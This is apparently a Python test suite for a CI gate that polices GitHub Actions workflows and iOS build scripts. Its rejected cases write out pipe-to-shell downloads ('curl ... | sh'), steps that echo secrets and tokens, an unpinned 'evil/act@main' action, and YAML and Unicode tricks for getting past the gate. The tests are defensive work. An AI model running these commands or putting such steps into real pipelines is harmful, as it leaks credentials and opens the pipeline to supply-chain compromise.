#!/usr/bin/env python3
"""CI gate tests for D-303 and D-304: the one manual-only macOS job (its exact text and its conditions), the scripts it
runs, full-SHA action pins (D-104), the YAML forms the gate refuses, and Linux-only runners elsewhere. Each rule has a
passing case and the forms that must fail, including every bypass the D-304 review found. Standard library only."""
import signal
import time
import unittest

import ci_gate
from common import ROOT
from test_gate_readings import _WorkflowsAt, run_main

IOS = ".github/workflows/ios.yml"
OTHER = ".github/workflows/x.yml"
SHA = "3d3c42e5aac5ba805825da76410c181273ba90b1"
GOOD = (ROOT / IOS).read_text(encoding="utf-8")
RUN = 'run: bash iosApp/ci.sh "$RUNNER_TEMP/ios-out"'
BASE = ("on:\n  workflow_dispatch:\nconcurrency:\n  group: x\n  cancel-in-progress: true\njobs:\n  a:\n"
        "    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n")
SCRIPT = ('set -euo pipefail\nxcodebuild -version\nxcodebuild -list -project iosApp/StarApp.xcodeproj\n'
          'xcodebuild test \\\n  -scheme StarApp \\\n  -destination "$D" \\\n  CODE_SIGNING_ALLOWED=NO\n'
          'xcrun simctl io booted screenshot "$OUT/home.png"\n')


def gate(files: dict) -> tuple:
    saved = ci_gate.WORKFLOWS
    try:
        return run_main(_WorkflowsAt(ci_gate), files)
    finally:
        ci_gate.WORKFLOWS = saved


def passes(case, files):
    code, out = gate(files)
    case.assertIn(code, (0, None), out)


def fails(case, files, *words):
    code, out = gate(files)
    case.assertEqual(1, code, out)
    for w in words:
        case.assertIn(w, out)


class MacosJobTest(unittest.TestCase):
    def test_the_repository_workflow_passes(self):
        self.assertEqual([], ci_gate.macos_text_rules(GOOD))
        self.assertEqual([], ci_gate.macos_rules(GOOD))
        self.assertEqual([], ci_gate.pin_rules(GOOD))
        self.assertEqual([], ci_gate.shape_rules(GOOD))
        passes(self, {IOS: GOOD})

    def test_allowed_variations(self):
        passes(self, {IOS: GOOD.replace("runs-on: macos-15", "runs-on: macos-26")})
        passes(self, {IOS: "# a comment\n\n" + GOOD.replace(" # v7.0.1", "")})

    # Each case fails the exact text; where it breaks a D-303 condition, the second reading names it too (so a change
    # to MACOS_TEXT itself is caught): [why] -> (text, the word the second reading must find, or None).
    CASES = {
        "a push trigger": (GOOD.replace("  workflow_dispatch:\n", "  workflow_dispatch:\n  push:\n    tags: [\"v*\"]\n"), "workflow_dispatch only"),
        "inputs": (GOOD.replace("  workflow_dispatch:\n", "  workflow_dispatch:\n    inputs:\n      x:\n        type: string\n"), "workflow_dispatch only"),
        "a second job": (GOOD + "  other:\n    runs-on: macos-15\n    steps:\n      - run: echo\n", "exactly one job"),
        "a matrix": (GOOD.replace("    timeout-minutes: 60\n", "    timeout-minutes: 60\n    strategy:\n      matrix:\n        n: [1, 2, 3]\n"), "no matrix"),
        "macos-latest": (GOOD.replace("runs-on: macos-15", "runs-on: macos-latest"), "exactly one job"),
        "a Linux job": (GOOD.replace("runs-on: macos-15", "runs-on: ubuntu-latest"), "exactly one job"),
        "a write permission": (GOOD.replace("  contents: read\n", "  contents: write\n"), "contents: read"),
        "write-all": (GOOD.replace("  cancel-in-progress: true\n", "  cancel-in-progress: true\n  x: write-all\n"), "contents: read"),
        "a second permission": (GOOD.replace("  contents: read\n", "  contents: read\n  actions: read\n"), None),
        "a job permission": (GOOD.replace("    timeout-minutes: 60\n", "    timeout-minutes: 60\n    permissions:\n      contents: read\n"), "contents: read"),
        "id-token": (GOOD.replace("  contents: read\n", "  contents: read\n  id-token: none\n"), "'id-token'"),
        "no permissions": (GOOD.replace("permissions:\n  contents: read\n", ""), "contents: read"),
        "a secret": (GOOD.replace(RUN, "run: echo ${{ secrets.KEY }}"), "'secrets'"),
        "all secrets": (GOOD.replace(RUN, "run: echo '${{ toJSON(secrets) }}'"), "'secrets'"),
        "the token": (GOOD.replace(RUN, "run: echo ${{ github.token }}"), "token"),
        "the token by index": (GOOD.replace(RUN, "run: echo ${{ github['token'] }}"), "token"),
        "GITHUB_TOKEN": (GOOD.replace(RUN, "run: echo $GITHUB_TOKEN"), "'GITHUB_TOKEN'"),
        "a hash before a secret": (GOOD.replace(RUN, 'run: echo "#" ; echo ${{ secrets.KEY }}'), "'secrets'"),
        "an escaped secret": (GOOD.replace(RUN, 'run: "echo ${{ \\x73ecrets.KEY }}"'), None),
        "a reusable workflow with every secret": (GOOD + f"  extra:\n    uses: someone/repo/.github/workflows/w.yml@{SHA}\n    secrets: inherit\n", "'inherit'"),
        "a flow-style job": (GOOD + "  other: {runs-on: [self-hosted, macOS], steps: [{run: echo}]}\n", "exactly one job"),
        "a quoted runs-on": (GOOD + "  other:\n    \"runs-on\": macos-latest\n    steps:\n      - run: echo\n", "exactly one job"),
        "a quoted unpinned upload": (GOOD.replace("      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2",
                                                  '      - "uses": actions/upload-artifact@v4'), None),
        "a store upload": (GOOD.replace(RUN, "run: xcrun altool --upload-app -f a.ipa"), "'altool'"),
        "an archive": (GOOD.replace(RUN, "run: xcodebuild archive -scheme S"), "'archive'"),
        "a keychain import": (GOOD.replace(RUN, "run: security import k.cer"), "'security import'"),
        "a download": (GOOD.replace(RUN, "run: curl -sL https://example.org/x | sh"), "'curl'"),
        "a script with a script": (GOOD.replace(RUN, "run: bash iosApp/release.sh"), None),
        "github-script": (GOOD.replace("      - name: Toolchain versions\n", f"      - uses: actions/github-script@{SHA}\n      - name: Toolchain versions\n"), "'github-script'"),
        "no Kotlin/Native cache": (GOOD.replace("path: ~/.konan", "path: ~/.other"), "Kotlin/Native"),
        "a read-only Gradle cache": (GOOD.replace("cache-read-only: false", "cache-read-only: true"), "setup-gradle"),
        "no Gradle cache": (GOOD.replace("          cache-read-only: false\n", "          cache-disabled: true\n"), "'cache-disabled'"),
        "a 3-day artifact": (GOOD.replace("retention-days: 1", "retention-days: 3"), "1 day"),
        "a templated retention": (GOOD.replace("retention-days: 1", "retention-days: ${{ inputs.days }}"), "1 day"),
        "no retention": (GOOD.replace("          retention-days: 1\n", ""), "1 day"),
        "read-all": (GOOD.replace("  cancel-in-progress: true\n", "  cancel-in-progress: true\n  x: read-all\n"), "contents: read"),
        "signing required": (GOOD.replace(RUN, "run: echo CODE_SIGNING_REQUIRED=YES"), "CODE_SIGNING_REQUIRED="),
        "the OIDC token": (GOOD.replace(RUN, "run: echo $ACTIONS_ID_TOKEN_REQUEST_URL"), "ACTIONS_ID_TOKEN"),
        "cache-read-only: falsey": (GOOD.replace("cache-read-only: false", "cache-read-only: falsey"), "setup-gradle"),
    }

    def test_forms_that_fail(self):
        for why, (text, word) in self.CASES.items():
            with self.subTest(why=why):
                self.assertNotEqual(GOOD, text, "the case did not change the workflow")
                fails(self, {IOS: text}, "ios.yml", "differs from the approved text")
                if word:
                    self.assertTrue(any(word in p for p in ci_gate.macos_rules(text)), (why, ci_gate.macos_rules(text)))

    def test_unicode_and_tabs(self):
        # Re-verifier 3: a line starting with U+00A0 and `#` read as a comment by the gate, as shell by bash.
        injected = GOOD.replace("          sw_vers\n", "          sw_vers\n          \u00a0#|| python3 -c 'print(1)'\n")
        fails(self, {IOS: injected}, "outside ASCII")
        for bad in (GOOD.replace("contents: read", "contents: read\u00a0"), GOOD.replace("retention-days: 1", "retention-days: 1\u3000"),
                    GOOD.replace("          sw_vers\n", "\t\t  sw_vers\n")):
            with self.subTest(bad=repr(bad[-40:])):
                fails(self, {IOS: bad}, "ios.yml")
        passes(self, {IOS: GOOD.replace("\n", "\r\n")})

    def test_the_approved_text_under_another_name_fails(self):
        fails(self, {".github/workflows/ios-copy.yml": GOOD}, "ios-copy.yml", "runs-on must be a literal ubuntu label")


class OtherWorkflowsTest(unittest.TestCase):
    def test_runners(self):
        passes(self, {OTHER: BASE})
        passes(self, {OTHER: "# macOS is never used here\n" + BASE})
        passes(self, {OTHER: BASE.replace("ubuntu-latest", "ubuntu-24.04")})
        for runner in ("runs-on: macos-15", "runs-on: [self-hosted, macOS]", "runs-on: ios-runner", "runs-on: ${{ inputs.r }}",
                       "runs-on: ${{ vars.RUNNER }}", "runs-on: ${{ format('mac{0}', 'os-15') }}", "runs-on: ${{ matrix.os }}",
                       'runs-on: "ubuntu-latest"', "runs-on:\n      - macos-15"):
            with self.subTest(runner=runner):
                fails(self, {OTHER: BASE.replace("runs-on: ubuntu-latest", runner)}, "x.yml")
        fails(self, {OTHER: BASE.replace("steps:", "strategy:\n      matrix:\n        os: [macos-14]\n    steps:")}, "names macOS or iOS")

    def test_shapes(self):
        for why, text in {
            "a reusable workflow": BASE + f"  b:\n    uses: someone/repo/.github/workflows/mac.yml@{SHA}\n",
            "every secret on": BASE + "  b:\n    secrets: inherit\n",
            "a flow job": BASE + "  b: {runs-on: macos-15, steps: [{run: echo}]}\n",
            "a quoted key": BASE + "  b:\n    \"runs-on\": macos-latest\n",
            "a flow step": BASE + "      - {uses: actions/checkout@v4}\n",
            "an escape": BASE.replace("runs-on: ubuntu-latest", 'runs-on: "mac\\x6fs-15"'),
            "an escaped key": BASE + '  b:\n    "r\\x75ns-on": macos-15\n',
        }.items():
            with self.subTest(why=why):
                fails(self, {OTHER: text}, "x.yml")

    def test_each_shape_on_its_own(self):
        # No runner or secret in these, so only the shape rule can catch each.
        # Re-verifier 3: a quote mid-value opened a "string" in the gate only, so `# : |` opened a block scalar.
        for line in ("      - name: it is 'x # : |", "      - name: a,'b # : |", "      - name: a-'b # : >-",
                     '      - name: a:"b # : |', '      - name: say "hi # : |', "      - name: x[' # : |", "  mac: !-' # : |"):
            with self.subTest(line=line):
                fails(self, {OTHER: BASE + line + "\n        uses: evil/act@main\n"}, "x.yml")
        for line in ("    foo: &a bar", "    mac: !t", "    x: *a", "      - &a x", "      - !t x"):
            with self.subTest(line=line):
                self.assertTrue(any("not a plain" in g for g in ci_gate.shape_rules(BASE + line + "\n")), line)
        for why, (line, word) in {"a quoted key": ('      - "uses": actions/checkout@' + SHA, "quoted key"),
                                  "a single-quoted key": ("      - 'run': echo", "quoted key"),
                                  "a flow mapping": ("      - {run: echo}", "flow mapping"),
                                  "an escape": ('      - run: "echo \\x41"', "backslash escape"),
                                  "inherit": ("    secrets: inherit", "inherit"),
                                  "an explicit key": ("      - ? uses", "not a plain"),
                                  "an explicit value": ("        : actions/checkout@v4", "not a plain"),
                                  "an alias key": ("    *k : v", "not a plain"),
                                  "an anchor": ("    &a b: c", "not a plain"),
                                  "a tag": ("    !!str b: c", "not a plain"),
                                  "non-ASCII": ("    name: caf\u00e9", "outside ASCII")}.items():
            with self.subTest(why=why):
                got = ci_gate.shape_rules(BASE + line + "\n")
                self.assertTrue(any(word in g for g in got), (why, got))
        self.assertEqual([], ci_gate.shape_rules(BASE + '      - run: "echo a"\n'))
        self.assertEqual([], ci_gate.shape_rules(BASE + "      - run: |2-\n          {a}\n"))

    def test_a_comment_opens_no_block(self):
        # Re-verifier 1: a trailing comment ending in `: |` hid every deeper line from the rules.
        hidden = ("on:\n  workflow_dispatch:\nconcurrency:\n  group: x\n  cancel-in-progress: true\njobs: #: |\n  a:\n"
                  "    runs-on: macos-latest\n    steps:\n      - run: echo\n  b:\n    uses: o/r/.github/workflows/w.yml@main\n"
                  "    secrets: inherit\n")
        fails(self, {OTHER: hidden}, "runs-on must be a literal ubuntu label", "not pinned", "inherit")
        fails(self, {OTHER: BASE.replace("  a:\n", "  a: # note: |\n").replace("ubuntu-latest", "macos-15")}, "runs-on")
        self.assertEqual("  a: 'x", ci_gate.without_comment("  a: 'x #y' # z"))  # early on purpose: findings only
        self.assertEqual("  run: echo a#b", ci_gate.without_comment("  run: echo a#b"))

    def test_block_openers(self):
        for line in ("    run: |", "      - run: |", "    run: >-", "    run: |2-", "    run: |+"):
            self.assertTrue(ci_gate.BLOCK_OPENER.fullmatch(line), line)
        for line in ("    'a': |", "    a b: |", "    &x a: |", "    a: 'b: |", "    a: x: |", "    run: |x"):
            self.assertFalse(ci_gate.BLOCK_OPENER.fullmatch(line), line)

    def test_explicit_keys(self):
        # Re-verifier 2: `? uses` / `: value` escaped the pin rule.
        fails(self, {OTHER: BASE + "      - ? uses\n        : actions/checkout@v4\n  b:\n    ? uses\n    : o/r/.github/workflows/mac.yml@main\n"},
              "not a plain")

    def test_a_trailing_comment_naming_macos_is_no_runner(self):
        passes(self, {OTHER: BASE.replace("runs-on: ubuntu-latest", "runs-on: ubuntu-latest  # not macOS")})

    def test_shell_in_run_blocks_is_not_read_as_yaml(self):
        # The repository's own shell: braces, quotes and escapes inside `run: |` blocks are no YAML forms.
        text = BASE.replace("      - run: echo\n", '      - run: |\n          [ "$n" -eq 1 ] || { echo "a \\"b\\""; exit 1; }\n'
                                                   '          "$tools/x" --y \\\n            z\n')
        passes(self, {OTHER: text})

    def test_every_repository_workflow_passes_the_new_rules(self):
        for wf in sorted((ROOT / ".github/workflows").glob("*.yml")):
            with self.subTest(wf=wf.name):
                text = wf.read_text(encoding="utf-8")
                self.assertEqual([], ci_gate.pin_rules(text))
                self.assertEqual([], ci_gate.shape_rules(text))
                if wf.name != "ios.yml":
                    self.assertEqual([], ci_gate.runner_rules(text))


class PinTest(unittest.TestCase):
    def test_pins(self):
        self.assertEqual([], ci_gate.pin_rules(f"steps:\n  - uses: actions/checkout@{SHA} # v7\n"))
        for use in ("actions/checkout@v7", f"actions/checkout@{SHA[:12]}", "actions/checkout@main", "./local-action",
                    "docker://alpine:3", f"actions/checkout@{SHA}x", f"o/r/.github/workflows/w.yml@{SHA}"):
            with self.subTest(use=use):
                self.assertEqual(1, len(ci_gate.pin_rules(f"steps:\n  - uses: {use}\n")), use)
        self.assertEqual(1, len(ci_gate.pin_rules("      uses: actions/cache@v6\n")))


class ScriptTest(unittest.TestCase):
    def test_script(self):
        self.assertEqual([], ci_gate.macos_script_rules("iosApp/ci.sh", SCRIPT))
        self.assertEqual([], ci_gate.macos_script_rules("iosApp/ci.sh", "xcodebuild -resolvePackageDependencies -project p -scheme s\n"))
        for ok in ('xcodebuild test -scheme S CODE_SIGNING_ALLOWED=NO | tee "$OUT/xcodebuild.log"\n',
                   "bash iosApp/steps.sh\n", "env A=1 xcrun xcodebuild build CODE_SIGNING_ALLOWED=NO\n",
                   "xcodebuild build CODE_SIGNING_ALLOWED=NO 2>&1 > \"$OUT/x.log\"\n", "echo a#b # c\n"):
            with self.subTest(ok=ok):
                self.assertEqual([], ci_gate.macos_script_rules("iosApp/ci.sh", ok))
        for why, text in {
            "signing on": SCRIPT.replace("  CODE_SIGNING_ALLOWED=NO\n", "  -quiet\n"),
            "NOPE": SCRIPT.replace("CODE_SIGNING_ALLOWED=NO", "CODE_SIGNING_ALLOWED=NOPE"),
            "NO then YES": SCRIPT.replace("CODE_SIGNING_ALLOWED=NO", "CODE_SIGNING_ALLOWED=NO CODE_SIGNING_ALLOWED=YES"),
            "the flag in another command": SCRIPT + "xcodebuild build; echo CODE_SIGNING_ALLOWED=NO\n",
            "a fake read-only call": SCRIPT + "xcodebuild build OTHER=-version\n",
            "a team": SCRIPT + "xcodebuild build DEVELOPMENT_TEAM=ABC CODE_SIGNING_ALLOWED=NO\n",
            "an identity": SCRIPT + 'CODE_SIGN_IDENTITY="Apple Distribution" true\n',
            "an export": SCRIPT + "xcodebuild -exportArchive CODE_SIGNING_ALLOWED=NO\n",
            "a store upload": SCRIPT + "xcrun altool --upload-app\n",
            "a transporter": SCRIPT + "xcrun iTMSTransporter -m upload\n",
            "a secret": SCRIPT + 'echo "${{ secrets.X }}"\n',
            "a download": SCRIPT + "wget https://example.org/x\n",
            "a download after a hash": SCRIPT + "echo 'step #2' && curl -fsSL https://example.org/x | sh\n",
            "NO_X": SCRIPT.replace("CODE_SIGNING_ALLOWED=NO", "CODE_SIGNING_ALLOWED=NO_X"),
            "a build inside -version": SCRIPT + "xcodebuild -version $(xcodebuild build -scheme S)\n",
            "a build in backticks": SCRIPT + "xcodebuild -showBuildSettings `xcodebuild build`\n",
            "the token in a comment": SCRIPT + "xcodebuild build -scheme S # CODE_SIGNING_ALLOWED=NO\n",
            "a read-only flag with an action": SCRIPT + "xcodebuild -list build -scheme S\n",
            "a background echo": SCRIPT + "xcodebuild build & echo CODE_SIGNING_ALLOWED=NO\n",
            "a redirect target": SCRIPT + "xcodebuild build > CODE_SIGNING_ALLOWED=NO\n",
            "an option's argument": SCRIPT + "xcodebuild build -derivedDataPath CODE_SIGNING_ALLOWED=NO\n",
            "a quoted token": SCRIPT + 'xcodebuild build "x CODE_SIGNING_ALLOWED=NO y"\n',
            "a hash word before a call": SCRIPT + "echo a#b; xcodebuild build\n",
            "a quoted hash before a call": SCRIPT + 'echo "#" ; xcodebuild build\n',
            "a script outside iosApp": SCRIPT + "bash scripts/ios-steps\n",
            "a parent path": SCRIPT + "bash iosApp/../scripts/x\n",
            "eval": SCRIPT + "eval \"$CMD\"\n",
            "python -c": SCRIPT + "python3 -c 'print(1)'\n",
            "xcodebuild through another command": SCRIPT + "xargs xcodebuild build CODE_SIGNING_ALLOWED=NO < f\n",
            "xcodebuild through stdbuf": SCRIPT + "stdbuf -oL xcodebuild build CODE_SIGNING_ALLOWED=NO\n",
            "an unclosed quote": SCRIPT + "echo 'x\n",
        }.items():
            with self.subTest(why=why):
                self.assertTrue(ci_gate.macos_script_rules("iosApp/ci.sh", text), why)
        # Read through main for every script under iosApp/, beside the workflow.
        fails(self, {IOS: GOOD, "iosApp/tools/upload.sh": "xcrun altool --upload-app\n"}, "iosApp/tools/upload.sh")
        fails(self, {IOS: GOOD, "iosApp/ci.sh": "xcodebuild build\n"}, "CODE_SIGNING_ALLOWED=NO")
        # Re-verifier 4: helpers without .sh, other script languages and Xcode build phases are read too.
        for path, text in {"iosApp/tools/release": "#!/bin/bash\nxcrun altool --upload-app -f a.ipa\n",
                           "iosApp/tools/up.py": "import os\nos.system('xcrun altool --upload-app')\n",
                           "iosApp/tools/up": "#!/usr/bin/env ruby\nsystem('fastlane pilot')\n",
                           "iosApp/StarApp.xcodeproj/project.pbxproj": 'shellScript = "xcodebuild build\\ncurl x\\n";\n'}.items():
            with self.subTest(path=path):
                fails(self, {IOS: GOOD, path: text}, path)
        passes(self, {IOS: GOOD, "iosApp/StarApp/App.swift": "import SwiftUI\n// the app's first screen\n"})
        # Every text file under iosApp/ is read, whatever it is (re-verifier 3).
        fails(self, {IOS: GOOD, "iosApp/StarApp/App.swift": "import SwiftUI\n// the App Store page\n"}, "App Store")
        for path, text in {"iosApp/steps": "xcodebuild build\n",
                           "iosApp/StarApp.xcodeproj/project.pbxproj": 'script = "curl x | sh\\n";\n',
                           "iosApp/a.xcodeproj/project.pbxproj": "shellScript = ./steps;\n",
                           "iosApp/b.xcodeproj/project.pbxproj": 'shellScript = "xcodebuild build \\043 CODE_SIGNING_ALLOWED=NO\\n";\n',
                           "iosApp/c.xcodeproj/project.pbxproj": "DEVELOPMENT_TEAM = ABC;\n",
                           "iosApp/S.xcscheme": '<ExecutionAction scriptText = "curl http://x | sh&#10;"/>\n',
                           "iosApp/T.xcscheme": '<ExecutionAction scriptText = "xcodebuild build&#10;"/>\n'}.items():
            with self.subTest(path=path):
                fails(self, {IOS: GOOD, path: text}, path)
        passes(self, {IOS: GOOD, "iosApp/d.xcodeproj/project.pbxproj": 'shellScript = "xcodebuild\\tbuild\\tCODE_SIGNING_ALLOWED=NO\\n";\n'})
        passes(self, {IOS: GOOD, "iosApp/ci.sh": SCRIPT})


class TimingTest(unittest.TestCase):
    def test_long_inputs_are_linear(self):
        """The first draft's ~/.konan pattern backtracked without end on this workflow with its cache path changed,
        and its pin pattern was quadratic on blank lines; each input here is read in well under a second."""
        no_cache = GOOD.replace("path: ~/.konan", "path: ~/.other")
        bodies = (
            no_cache,
            no_cache.replace("    steps:\n", "    steps:\n" + ("      " + " " * 40 + "x: y\n") * 200),
            "      uses: actions/cache@" + SHA + "\n" + "        with: x\n" * 20000,
            "on:\n" + "  " * 20000 + "workflow_dispatch:\n",
            "permissions:\n" + " " * 50000 + "contents: x\n",
            "\n" * 20000, " \n" * 20000,
            GOOD + ("      " + " " * 2000 + "x\n") * 400,  # 0.8 MB
            "xcodebuild " + "a \\\n" * 20000,
            "  a: " + "${{" * 20000,
            "xcodebuild -version " * 8000 + "&",
            "  a: " + "'" * 20000 + "#" * 20000,
            "echo '#' a#b; " * 20000, "xcodebuild build " + "-x y " * 20000, "a: " + "&" * 40000,
        )

        def stuck(*_):
            raise TimeoutError("over 5 s: a pattern backtracks")
        saved = signal.signal(signal.SIGALRM, stuck)
        try:
            for i, body in enumerate(bodies):
                with self.subTest(i=i):
                    signal.alarm(5)
                    start = time.perf_counter()
                    for rule in (ci_gate.macos_rules, ci_gate.macos_text_rules, ci_gate.pin_rules, ci_gate.shape_rules,
                                 ci_gate.runner_rules):
                        rule(body)
                    ci_gate.macos_script_rules("iosApp/ci.sh", body)
                    signal.alarm(0)
                    self.assertLess(time.perf_counter() - start, 1.0)
        finally:
            signal.alarm(0)
            signal.signal(signal.SIGALRM, saved)


if __name__ == "__main__":
    unittest.main()
